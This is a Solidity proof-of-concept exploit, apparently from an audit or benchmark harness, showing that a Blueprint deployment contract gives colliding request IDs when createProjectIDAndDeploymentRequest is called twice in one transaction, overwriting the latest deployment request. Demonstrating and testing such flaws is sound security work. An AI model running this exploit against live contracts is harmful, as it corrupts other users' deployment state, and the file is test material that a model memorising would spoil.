// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintDeployment_185_L13_r1 {
    function createProjectIDAndDeploymentRequest(
        bytes32 projectId,
        string calldata base64Proposal,
        string calldata serverURL
    ) external returns (bytes32 requestID);
}

contract Batcher_185_L13_r1 {
    function batch(
        address target,
        bytes32 projectId,
        string calldata base64Proposal,
        string calldata serverURL
    ) external returns (bytes32 first, bool secondOk, bytes32 second) {
        first = IBlueprintDeployment_185_L13_r1(target).createProjectIDAndDeploymentRequest(
            projectId, base64Proposal, serverURL
        );

        (bool ok, bytes memory ret) = target.call(
            abi.encodeWithSelector(
                IBlueprintDeployment_185_L13_r1.createProjectIDAndDeploymentRequest.selector,
                projectId,
                base64Proposal,
                serverURL
            )
        );

        secondOk = ok;
        if (ok && ret.length >= 32) {
            second = abi.decode(ret, (bytes32));
        }
    }
}

contract Exploit_185_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        Batcher_185_L13_r1 batcher = new Batcher_185_L13_r1();
        bytes32 pid = keccak256("same-block-project");
        string memory proposal = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://app.crestal.network";

        (bytes32 first, bool secondOk, bytes32 second) =
            batcher.batch(address(blueprint), pid, proposal, serverURL);

        assertTrue(secondOk, "second createProjectIDAndDeploymentRequest reverted");
        assertEq(first, second, "requestIDs did not collide");
        assertEq(
            blueprint.getLatestDeploymentRequestID(address(batcher)),
            second,
            "latest deployment request was not overwritten"
        );
    }
}
